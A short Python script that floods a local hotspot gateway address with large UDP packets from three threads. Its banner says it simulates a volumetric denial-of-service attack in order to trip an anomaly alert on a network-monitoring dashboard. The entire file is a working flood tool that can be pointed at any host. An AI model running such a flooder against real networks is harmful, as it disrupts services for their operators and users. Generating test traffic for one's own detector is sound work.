import socket
import time
import threading

def udp_flood():
    # Flood the Hotspot Gateway to trigger the Interface bandwidth monitor
    target_ip = "192.168.137.1" 
    target_port = 9999
    
    # 64KB payload
    payload = b"X" * 65507 
    
    sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    print("[*] Initiating simulated UDP Data Flood...")
    
    bytes_sent = 0
    start_time = time.time()
    
    while True:
        try:
            sock.sendto(payload, (target_ip, target_port))
            bytes_sent += len(payload)
            
            # Print stats every second
            if time.time() - start_time >= 1.0:
                mbps = (bytes_sent * 8) / (1024 * 1024)
                print(f"[+] Flooding at ~{mbps:.2f} Mbps")
                bytes_sent = 0
                start_time = time.time()
                
        except KeyboardInterrupt:
            print("\n[!] Stopped Flood")
            break
        except Exception as e:
            pass

if __name__ == "__main__":
    print("-" * 50)
    print("WARNING: Simulated Volumetric DoS Attack script")
    print("This will heavily spike your local psutil network counters")
    print("and trigger the Anomaly Alert on the dashboard.")
    print("Press CTRL+C at any time to stop.")
    print("-" * 50)
    
    # Run in multiple threads to aggressively push bandwidth
    for _ in range(3):
        threading.Thread(target=udp_flood, daemon=True).start()
        
    try:
        while True:
            time.sleep(1)
    except KeyboardInterrupt:
        print("\nExiting.")
